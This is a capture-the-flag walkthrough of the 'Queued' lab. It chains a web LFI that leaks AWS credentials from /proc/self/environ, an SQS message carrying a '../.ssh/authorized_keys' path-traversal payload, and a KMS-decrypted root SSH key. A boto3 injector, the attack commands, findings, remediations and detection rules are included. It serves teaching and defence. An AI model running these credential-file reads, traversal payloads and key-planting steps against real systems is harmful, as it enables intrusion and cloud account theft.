# Hack Smarter: Queued — Full Walkthrough

**Box:** Queued
**Platform:** [Hack Smarter Labs](https://hack-smarter.com)
**Difficulty:** Easy
**Categories:** Web Application, AWS, SQS, S3, KMS
**Author:** Syntropy Security (https://www.hacksmarter.org/completion/b7fca8ae52a8567d)
**Date:** December 2026

---

## Intro

Queued is an Easy-difficulty lab hosted on Hack Smarter Labs. It is a realistic simulation of a common class of cloud compromise:

> A web application has been deployed on an EC2 instance with AWS credentials sitting in its process environment. Those credentials are more privileged than the application needs. A web vulnerability exposes the credentials, and the credentials open a path that ends in root.

The lab exists specifically to teach the pivot from a **web vulnerability** to a **cloud vulnerability**. This writeup walks through every step, explains every AWS concept as it first appears, and documents the tools that were tried but did not apply — because knowing which tool is the *wrong* tool is as important as knowing which one is right.

---

## Background: The AWS services you need to know

**IAM (Identity and Access Management)** is the account's user and permissions database. Every AWS API call is made on behalf of some IAM *principal* — either an IAM user (a permanent identity with a password and usually programmatic credentials) or an IAM role (an identity that can be temporarily assumed, most commonly by an EC2 instance). Permissions are attached via **policies**, which are JSON documents listing allowed and explicitly denied actions on resources.

**Access Keys** are the long-lived credentials for an IAM user. Every access key is a pair: an Access Key ID (public, starts with `AKIA`) and a Secret Access Key (private, 40 characters). They inherit every permission the user has.

**STS (Security Token Service)** is the "who am I?" endpoint. `aws sts get-caller-identity` returns the account ID, ARN, and user ID of the principal currently configured. **Always** run this first when you obtain a new set of credentials.

**SQS (Simple Queue Service)** is a managed message queue. Applications write messages to a **queue** and workers pop them off and process them. SQS does not delete a message when it is read — it marks it "in flight" (invisible) for a **visibility timeout** (default 30 seconds). If the consumer does not explicitly delete the message, it becomes visible again and can be re-read.

**S3 (Simple Storage Service)** is object storage. An S3 **bucket** is a namespace, and **objects** are the files inside. Object-level permissions are managed via IAM policies.

**KMS (Key Management Service)** manages encryption keys. When you encrypt with KMS, the key material never leaves AWS. Whether you are allowed to decrypt is entirely a policy question: the key has a **key policy** attached to itself, and can grant permissions to IAM principals via **grants**.

Those five services are the entire AWS vocabulary for this lab.

---

## Recon

```
$ export TARGET=<TARGET_IP>
$ nmap -p- --min-rate 1000 $TARGET
PORT     STATE SERVICE
22/tcp   open  ssh
8080/tcp open  http-proxy
```

Version scan:

```
$ nmap -p 22,8080 -sV -sC $TARGET
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.20
8080/tcp open  http     Werkzeug httpd 3.0.1 (Python 3.12.3)
|_http-title: Nyan CMS ♡ Home
```

Two ports: SSH and a Flask application (Werkzeug is Flask's WSGI server). The title tells us it is a file-manager-style app — the classic source of LFI and path traversal vulnerabilities.

---

## Exploring the web application

The URL for viewing a note is:

```
http://$TARGET:8080/editor?file=test
```

That `?file=` parameter is the attack surface. If the server does not validate the path, we can request any file on disk. That is Local File Inclusion.

Start a terminal logger before exploitation:

```bash
$ cd ~/queued
$ script -a evidence/terminal-log.txt
```

### Testing the LFI

```
http://$TARGET:8080/editor?file=../../../../etc/passwd
```

The response was the full contents of `/etc/passwd`:

```
root:x:0:0:root:/root:/bin/bash
...
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
gregor:x:1001:1001::/home/gregor:/bin/bash
```

Two users of interest: `ubuntu` (EC2 default) and `gregor` (non-default, has a login shell). `gregor` will be our pivot target.

**LFI confirmed.**

---

## Reading the environment: stealing AWS credentials

Linux exposes each process's environment block as `/proc/<pid>/environ`, and the current process's own environment is `/proc/self/environ`.

```
http://$TARGET:8080/editor?file=../../../../proc/self/environ
```

The response contains:

```
LANG=C.UTF-8
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/snap/bin
USER=www-data
HOME=/var/www
...
AWS_ACCESS_KEY_ID=AKIAXXXXXXXXXXXXXXXX
AWS_SECRET_ACCESS_KEY=xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
AWS_DEFAULT_REGION=us-east-1
```

Three things:

1. The web process runs as `www-data` — not privileged on the OS.
2. AWS credentials are in the environment block — the misconfiguration.
3. The region is `us-east-1`.

Copy the values to a scratch file outside the repository:

```bash
$ mkdir -p ~/queued/notes
$ cat > ~/queued/notes/creds-web.txt <<EOF
AWS_ACCESS_KEY_ID=AKIAXXXXXXXXXXXXXXXX
AWS_SECRET_ACCESS_KEY=xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
AWS_DEFAULT_REGION=us-east-1
EOF
$ chmod 600 ~/queued/notes/creds-web.txt
```

---

## Assuming the web identity

Configure the AWS CLI profile:

```bash
$ aws configure --profile web
AWS Access Key ID [None]: AKIAXXXXXXXXXXXXXXXX
AWS Secret Access Key [None]: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
Default region name [None]: us-east-1
Default output format [None]:
```

Verify identity:

```bash
$ aws sts get-caller-identity --profile web
{
    "UserId": "AIDAXXXXXXXXXXXXXXXXX",
    "Account": "<ACCOUNT_ID>",
    "Arn": "arn:aws:iam::<ACCOUNT_ID>:user/web"
}
```

The ARN tells us it is an IAM **user** called `web` — a long-lived identity, not a role. The credentials only expire if rotated or the lab resets.

---

## Enumerating AWS permissions

### What we tried, and what actually worked

The honest record of enumeration, including the tools that did not fit:

**Pacu — `iam__enum_permissions`.** Pacu imports the credential, then queries `iam:GetUser`, `iam:ListAttachedUserPolicies`, `iam:ListUserPolicies`, `iam:ListGroupsForUser`. For the `web` user, all three IAM read calls returned:

```
[iam__enum_permissions]   web...
[iam__enum_permissions]     List groups for user failed
[iam__enum_permissions]       FAILURE: MISSING REQUIRED AWS PERMISSIONS
[iam__enum_permissions]     List user policies failed
[iam__enum_permissions]       FAILURE: MISSING REQUIRED AWS PERMISSIONS
[iam__enum_permissions]     List attached user policies failed
[iam__enum_permissions]       FAILURE: MISSING REQUIRED AWS PERMISSIONS
```

That is a **finding**, not a failure. The `web` user cannot read its own IAM policies. Permissions must be discovered by probing, not by policy inspection.

**Pacu — `iam__privesc_scan`.** This module attempts 21 escalation methods. Every method requires IAM write permissions (`iam:CreatePolicyVersion`, `iam:PassRole`, `iam:AttachUserPolicy`, etc.) that the `web` user does not hold. Every method returned `AccessDenied`. The module is not applicable to an identity with no IAM write permissions. **Documented as a negative finding; not used to advance the chain.**

**pathrunner — `show modules`.** Loaded the `gregor` credential and listed all 81 modules. Every module targets an IAM-to-IAM escalation path (`iam:PassRole` + service creation, `iam:CreatePolicyVersion`, `iam:AttachUserPolicy`, `sts:AssumeRole`). The Queued lab's path is not an IAM escalation. **No module applies. Documented as a negative finding; not used to advance the chain.**

**PMapper — graph analysis.** Installed via pipx. Failed on startup with:

```
ImportError: cannot import name 'Mapping' from 'collections'
```

PMapper was written for Python ≤3.9. Kali ships Python 3.14, where `Mapping` moved to `collections.abc`. This is a known PMapper compatibility issue. Workaround via `uv tool install principalmapper --python 3.9.21` exists but was not applied in this session. **The negative IAM finding was already established by Pacu's three `MISSING REQUIRED AWS PERMISSIONS` errors. PMapper was documented as incompatible with the current Kali Python and did not contribute to the chain.**

### What did work: targeted API queries

Rather than wide enumeration (CloudFox `all-checks` issued 1,058 API calls; 826 returned `AccessDenied`), the productive approach was to query only the services we had a lead on. The `web` user is a low-privilege identity; wide enumeration wastes time.

Query SQS directly:

```bash
$ aws sqs list-queues --profile web
{
    "QueueUrls": [
        "https://sqs.us-east-1.amazonaws.com/<ACCOUNT_ID>/reports"
    ]
}
```

One queue. Named `reports`. That is the pivot.

**Methodology lesson:** enumerate wide when you have no leads; enumerate narrow when you do. `web` is designed to be scoped to one service and one resource. The `all-checks` approach generates 826 `AccessDenied` lines for every useful one. Ask only what you need.

---

## Reading the consumer source

We know there is a queue. We do not know what consumes it. Use the LFI to read the cron script:

```
http://$TARGET:8080/editor?file=../../../../opt/report.sh
```

The response:

```bash
#!/bin/bash
# Expected message body: filename=report.txt, content=malicious activity

report=$(aws sqs receive-message \
    --queue-url 'https://sqs.us-east-1.amazonaws.com/<ACCOUNT_ID>/reports' \
    --region 'us-east-1' \
    --query 'Messages[0].Body' \
    --output text)

if [[ -n "$report" && "$report" != "None" ]]; then
    filename=$(echo "$report" | cut -d ',' -f 1 | cut -d '=' -f 2)
    content=$(echo "$report" | cut -d ',' -f 2- | cut -d '=' -f 2-)

    echo "$content" > "/home/gregor/reports/$filename"
fi
```

Line-by-line analysis:

**Lines 1-2** — the comment documents the expected message format: `filename=..., content=...`, **not JSON**.

**Lines 4-8** — `aws sqs receive-message` on the `reports` queue. `--query 'Messages[0].Body'` extracts just the body; `--output text` outputs it raw. Assigned to `$report`.

**Line 10** — if the body is non-empty and not the literal string `None` (the CLI quirk when the queue is empty).

**Line 11** — `filename=$(echo "$report" | cut -d ',' -f 1 | cut -d '=' -f 2)`. Split on commas, take piece 1; split on `=`, take piece 2. For `filename=report.txt, content=hello`, yields `report.txt`.

**Line 12** — `content=$(echo "$report" | cut -d ',' -f 2- | cut -d '=' -f 2-)`. Split on commas, take piece 2 onward; split on `=`, take piece 2 onward. For `filename=report.txt, content=hello world`, yields `hello world`.

**Line 14** — `echo "$content" > "/home/gregor/reports/$filename"`. **The critical line.** `$filename` is not validated or canonicalised. Traversal is possible: `../.ssh/authorized_keys` escapes `/home/gregor/reports/` and lands in `/home/gregor/.ssh/authorized_keys`.

Three facts:

1. **Message format is plain text**, not JSON.
2. **Base directory** is `/home/gregor/reports/`; traversal is one level: `../.ssh/authorized_keys`.
3. **The script never calls `DeleteMessage`.** Messages cycle through visible/invisible indefinitely. Stale messages from earlier attempts block newer ones — the failure mode that cost the most time on this box.

---

## Building the exploit

1. Generate an SSH keypair.
2. Send an SQS message with body `filename=../.ssh/authorized_keys, content=<public key>`.
3. Wait for the cron to run.
4. SSH in as `gregor`.

Generate the keypair:

```bash
$ ssh-keygen -t ed25519 -f ~/.ssh/gregor_key -N ""
```

The custom boto3 injector (`evidence/send_message.py`) — chosen over the `aws sqs send-message` one-liner for reusability, auditability, and cleaner handling of the public key:

```python
import boto3

session = boto3.Session(profile_name="web")
sqs = session.client("sqs", region_name="us-east-1")

QUEUE_URL = "https://sqs.us-east-1.amazonaws.com/<ACCOUNT_ID>/reports"

with open("/home/kali/.ssh/gregor_key.pub") as f:
    PUBLIC_KEY = f.read().strip()

MESSAGE_BODY = f"filename=../.ssh/authorized_keys, content={PUBLIC_KEY}"

response = sqs.send_message(QueueUrl=QUEUE_URL, MessageBody=MESSAGE_BODY)
print("Message sent. MessageId:", response["MessageId"])
```

Key choices:

- **`boto3.Session(profile_name="web")`** — uses the credential store; no keys in code.
- **Plain-text f-string** — matches `report.sh`'s `cut` parser exactly. JSON would fail silently.
- **`.strip()`** — removes the trailing newline from the public key. SSH rejects keys with embedded newlines.

### Purge the queue first

The cron script does not call `DeleteMessage`. Messages from earlier failed attempts persist and block newer ones. Always purge before sending:

```bash
$ aws sqs purge-queue \
    --queue-url "https://sqs.us-east-1.amazonaws.com/<ACCOUNT_ID>/reports" \
    --profile web

$ aws sqs get-queue-attributes \
    --queue-url "https://sqs.us-east-1.amazonaws.com/<ACCOUNT_ID>/reports" \
    --attribute-names "ApproximateNumberOfMessages" "ApproximateNumberOfMessagesNotVisible" \
    --profile web
{
    "Attributes": {
        "ApproximateNumberOfMessages": "0",
        "ApproximateNumberOfMessagesNotVisible": "0"
    }
}
```

Send:

```bash
$ python3 evidence/send_message.py
Message sent. MessageId: <uuid>
```

### Verification

Wait 90 seconds. Check queue attributes:

```bash
$ aws sqs get-queue-attributes \
    --queue-url "https://sqs.us-east-1.amazonaws.com/<ACCOUNT_ID>/reports" \
    --attribute-names "ApproximateNumberOfMessages" "ApproximateNumberOfMessagesNotVisible" \
    --profile web
{
    "Attributes": {
        "ApproximateNumberOfMessages": "0",
        "ApproximateNumberOfMessagesNotVisible": "1"
    }
}
```

`0 / 1` means: one message was read recently and is within its visibility timeout. The cron consumed it.

The more reliable verification — and the one that catches format errors — is to use the LFI to read the file the cron wrote:

```
http://$TARGET:8080/editor?file=../../../../home/gregor/.ssh/authorized_keys
```

If your public key appears, the injection worked. If it is empty after 3 minutes, the message format was wrong and the payload needs iteration.

### SSH as gregor

```bash
$ ssh -i ~/.ssh/gregor_key gregor@$TARGET
gregor@ip-XX-XX-XX-XX:~$ cat user.txt
6455efc98c9902567ebaccc61dc17124
```

**User flag:** `6455efc98c9902567ebaccc61dc17124`

---

## Lateral movement: gregor's AWS credentials

```
gregor@ip-XX-XX-XX-XX:~$ cat ~/.aws/credentials
[default]
aws_access_key_id = AKIAYYYYYYYYYYYYYYYY
aws_secret_access_key = yyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyy
```

A fresh set of keys. Configure a second profile on Kali:

```bash
$ aws configure --profile gregor
```

Verify:

```bash
$ aws sts get-caller-identity --profile gregor
{
    "UserId": "AIDAYYYYYYYYYYYYYYYY",
    "Account": "<ACCOUNT_ID>",
    "Arn": "arn:aws:iam::<ACCOUNT_ID>:user/gregor"
}
```

A different IAM user in the same account.

---

## S3 enumeration

```bash
$ aws s3 ls --profile gregor
2024-09-12 15:43:21 backups-<ACCOUNT_ID>

$ aws s3 ls s3://backups-<ACCOUNT_ID>/ --profile gregor
2024-09-12 15:43:22       1560 access.enc
```

One object: `access.enc`. Download:

```bash
$ mkdir -p ~/queued/evidence
$ aws s3 cp s3://backups-<ACCOUNT_ID>/access.enc ~/queued/evidence/access.enc --profile gregor
```

Inspect before decrypting:

```bash
$ jq 'keys' evidence/access.enc
[
  "CiphertextBlob",
  "KeyId"
]
$ jq -r '.KeyId' evidence/access.enc
arn:aws:kms:us-east-1:<ACCOUNT_ID>:key/<KEY_ID>
```

A KMS envelope: encrypted blob plus the key that decrypts it.

Extract the ciphertext and decrypt:

```bash
$ jq -r '.CiphertextBlob' evidence/access.enc | base64 -d > evidence/ciphertext.bin

$ aws kms decrypt \
    --ciphertext-blob fileb://evidence/ciphertext.bin \
    --query Plaintext \
    --output text \
    --profile gregor \
    | base64 -d > evidence/root_key

$ head -1 evidence/root_key
-----BEGIN OPENSSH PRIVATE KEY-----
```

Note on `fileb://` — the `b` means "read as binary." For text, use `file://`. Get it wrong and KMS returns `InvalidCiphertextException`.

---

## Root

```bash
$ chmod 600 evidence/root_key
$ ssh -i evidence/root_key root@$TARGET
root@ip-XX-XX-XX-XX:~# cat /root/root.txt
f33109e01d99d64775459d1dd41d593e
```

**Root flag:** `f33109e01d99d64775459d1dd41d593e`

Full compromise.

---

## Why each step worked (the mental model)

1. **LFI → `/proc/self/environ` → credentials.** Any file-read primitive on a cloud-hosted process is a credential-disclosure primitive, unless the process was started without static credentials. The correct design is an IAM role, not environment variables.

2. **Credentials → identity.** `aws sts get-caller-identity` tells you what a credential is, in one command, without side effects. Run it every time you obtain a new credential.

3. **Identity → permissions.** AWS permissions are non-obvious and non-uniform. When IAM read APIs are denied (as they were for `web`), permissions must be discovered by API probing. Wide enumeration burns API calls; targeted queries save time.

4. **Permissions → consumer source.** SQS `SendMessage` is a data-injection primitive into whatever process consumes the queue. The consumer's behaviour determines the impact. Read the source.

5. **Consumer → lateral identity.** OS users often have corresponding IAM users in their home directory. The OS boundary and the cloud boundary are not the same; a non-privileged OS user with an AWS credential is a full lateral move into cloud services.

6. **Lateral identity → data encryption key.** KMS decryption permission is a policy question, not a cryptographic one. If a principal has `kms:Decrypt`, the plaintext is as good as compromised.

---

## Findings

### F-01: Local File Inclusion in `/editor?file=`

**Severity:** Critical (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N, 8.6)
**Location:** `http://<target>:8080/editor?file=`
**Description:** The `file` query parameter is passed directly to a file-open call without path validation. Unauthenticated arbitrary file read.
**Impact:** Leaks AWS credentials (F-02).
**Remediation:** Static allow-list; reject `..` and `/`; canonicalise with `realpath` and assert the result is inside the application base directory.

### F-02: AWS credentials present in the web process environment

**Severity:** Critical (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H, 10.0)
**Location:** `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY` in the web service process environment.
**Description:** The web app was launched with long-lived IAM user credentials in its environment.
**Impact:** Any file read on `/proc/*/environ` yields a long-lived AWS identity.
**Remediation:** Attach an EC2 instance profile (IAM role); use IMDSv2 for short-lived credentials. Delete the `web` IAM user.

### F-03: Web IAM user has `sqs:SendMessage` on the `reports` queue

**Severity:** High (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:N/I:H/A:H, 7.7)
**Location:** IAM user `web` → `sqs:SendMessage` on `arn:aws:sqs:us-east-1:<account>:reports`.
**Description:** The web user can inject messages into a queue whose consumer trusts its input.
**Impact:** Enables F-04.
**Remediation:** Remove `sqs:SendMessage` from `web`. If required, restrict the queue ARN and add an SQS `Condition` on `aws:SourceArn`.

### F-04: Path traversal in `/opt/report.sh`

**Severity:** Critical (CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H, 8.8)
**Location:** `/opt/report.sh` (cron job, runs as `gregor`, every minute).
**Description:** Reads SQS message; writes `content` to `/home/gregor/reports/<filename>` where `<filename>` is unvalidated. No canonicalisation.
**Impact:** Arbitrary file write as `gregor`; escalates to `.ssh/authorized_keys` and SSH access.
**Remediation:** Canonicalise with `realpath`; reject paths outside `/home/gregor/reports/`. Add `aws sqs delete-message` after processing.

### F-05: `gregor` has AWS credentials in `~/.aws/credentials`

**Severity:** High (CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N, 8.0)
**Location:** `/home/gregor/.aws/credentials`
**Description:** Long-lived IAM user credentials stored on the OS user's home directory.
**Impact:** Any compromise of `gregor`'s OS account is a cloud-account compromise.
**Remediation:** Use IAM roles for EC2 workloads. OS users should never hold static AWS credentials.

### F-06: `gregor` IAM user can decrypt the root-key KMS envelope

**Severity:** Critical (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H, 9.9)
**Location:** S3 `s3://backups-<account>/access.enc` + KMS key `arn:aws:kms:us-east-1:<account>:key/<id>`.
**Description:** `gregor` has both `s3:GetObject` on the `backups` bucket and `kms:Decrypt` on the KMS key. The object contains the root SSH private key.
**Impact:** Full EC2 instance compromise.
**Remediation:** KMS key policy should grant `kms:Decrypt` only to a break-glass role. Rotate the root key on any suspicion of compromise.

### F-07: No console-federation path exists from any compromised identity

**Severity:** Informational (negative finding)
**Description:** Three identity sources were evaluated for AWS Console access via `sts:GetFederationToken`:

1. **`gregor` IAM user** — `aws_consoler` returned `AccessDenied` on `sts:GetFederationToken`. Confirmed with direct `aws sts get-federation-token`.
2. **EC2 instance profile** — IMDSv2 endpoint returned HTTP 404 on `/latest/meta-data/iam/security-credentials/`, confirming no IAM role is attached to the instance.
3. **AWS account root user** — no permanent access keys exist on the instance (correct practice).

**Impact:** Console pivot is not achievable. The credential chain terminates at CLI-level data exfiltration (`s3:GetObject`, `kms:Decrypt`), which was sufficient for full compromise.

**Note on scope:** The root OS user can read the box, but the AWS account root user has no programmatic credentials on the instance. These are two different identities.

---

## Detection

**F-01 (LFI):** WAF rule: any request with `../` in a query parameter. Access-log regex: `\?.*file=.*\.\.`.

**F-02 (environment credential leak):** EDR scanning of `/proc/*/environ` for `AWS_` prefixed variables. Cheaper alternative: detect `sts:GetCallerIdentity` from a source outside the known-application IP range.

**F-03 (SQS `SendMessage`):** CloudTrail `SendMessage` events from a principal that has never sent to that queue. Baseline per queue ARN.

**F-04 (cron path traversal):** Filebeat or Falco monitoring of `/home/gregor/.ssh/authorized_keys` for content changes.

**F-05 (`.aws/credentials` on disk):** AWS GuardDuty flags IAM user credentials used from an unusual location. Enable GuardDuty in every account.

**F-06 (KMS `Decrypt`):** CloudTrail `Decrypt` events. Baseline principals per key ARN. Review key policies for any principal that is a *user* (not a role).

**F-07 (no console path):** No detection needed — this is a positive finding about least-privilege design. The absence of `sts:GetFederationToken` and instance profiles is what a hardened account should look like.

The cloud-side detections depend on baselining, and baselining depends on knowing which principals call which APIs.

---

## Tools tried but not applicable to this lab

Documented for the reader's benefit, because knowing which tool is the *wrong* tool is as important as knowing which one is right.

| Tool | Why it did not apply |
|---|---|
| **Pacu `iam__privesc_scan`** | 21 escalation methods, all require IAM write permissions the `web` user does not hold. Every attempt returned `AccessDenied`. The lab path is not an IAM escalation. |
| **pathrunner** | 81 modules, all IAM-to-IAM escalation (`iam:PassRole` + service creation, `iam:CreatePolicyVersion`, `iam:AttachUserPolicy`, `sts:AssumeRole`). No module applies to a queue-injection path. |
| **PMapper** | `ImportError: cannot import name 'Mapping' from 'collections'` — PMapper targets Python ≤3.9; Kali ships Python 3.14. Workaround (`uv tool install --python 3.9.21`) exists but the negative IAM finding was already confirmed by Pacu. |
| **`aws_consoler`** | `gregor` lacks `sts:GetFederationToken`; the instance has no IAM role. See F-07. |
| **CloudFox `all-checks`** | Ran 1,058 API calls; 826 returned `AccessDenied`. A targeted `aws sqs list-queues` was sufficient. Wide enumeration is for when you have no leads; here, we had one. |

---

## Tools used

| Tool | Purpose | Why |
|---|---|---|
| `nmap` | Service identification | Fast top-1000 scan |
| Firefox | LFI testing | Manual HTTP is faster than scripting |
| `aws-cli` | AWS API calls | Canonical, well-documented |
| `boto3` | Custom SQS injector | Reusable, auditable, version-controlled |
| `jq` | KMS envelope parsing | Standard JSON tool |
| `openssh` | Key generation and login | The exploit's vehicle |
| `script` | Terminal logging | Evidence trail |
| Pacu | Credential ingestion and verification | `whoami` and `iam__enum_permissions` confirmed the credential and the negative IAM finding |

---

## What I learned

1. **The process environment is a credential source.** Any file read on `/proc/*/environ` is a credential-disclosure primitive. The mitigation is IAM roles, not environment variables.

2. **Read the consumer source, don't guess.** Every failed attempt on this box came from a wrong guess about the SQS message format. The correct format was one LFI read away.

3. **SQS without `DeleteMessage` is a trap.** Stale messages block new ones indefinitely. Purge before each new attempt.

4. **Knowing which tool does not apply is a skill.** Pacu `privesc_scan`, pathrunner, and CloudFox `all-checks` all looked relevant, and none of them advanced the chain. Documenting why is more valuable than pretending they worked.

5. **Enumerate narrow when you have a lead.** 1,058 API calls returning 826 `AccessDenied` is not reconnaissance; it is noise. One `aws sqs list-queues` was enough.

6. **KMS is a policy surface, not a cryptographic one.** The question is never "how does AES work"; it is "which principals can call `kms:Decrypt` on this key, and why."

7. **Least privilege is a chain property.** Each finding on its own is High. The chain — LFI → credentials → SQS → cron → lateral → KMS → root — is Critical. That is how real breaches work.

---

## References

- [Hack Smarter Labs](https://hack-smarter.com)
- [AWS IAM best practices](https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html)
- [KMS key policies](https://docs.aws.amazon.com/kms/latest/developerguide/key-policies.html)
- [CloudFox](https://github.com/BishopFox/cloudfox)
- [Pacu](https://github.com/RhinoSecurityLabs/pacu)
- [PMapper](https://github.com/nccgroup/PMapper)
- [aws_consoler](https://github.com/NetSPI/aws_consoler)
- [pathrunner](https://github.com/DataDog/pathrunner)
- [Kali Python packages guide](https://www.kali.org/docs/general-use/python3-external-packages/)
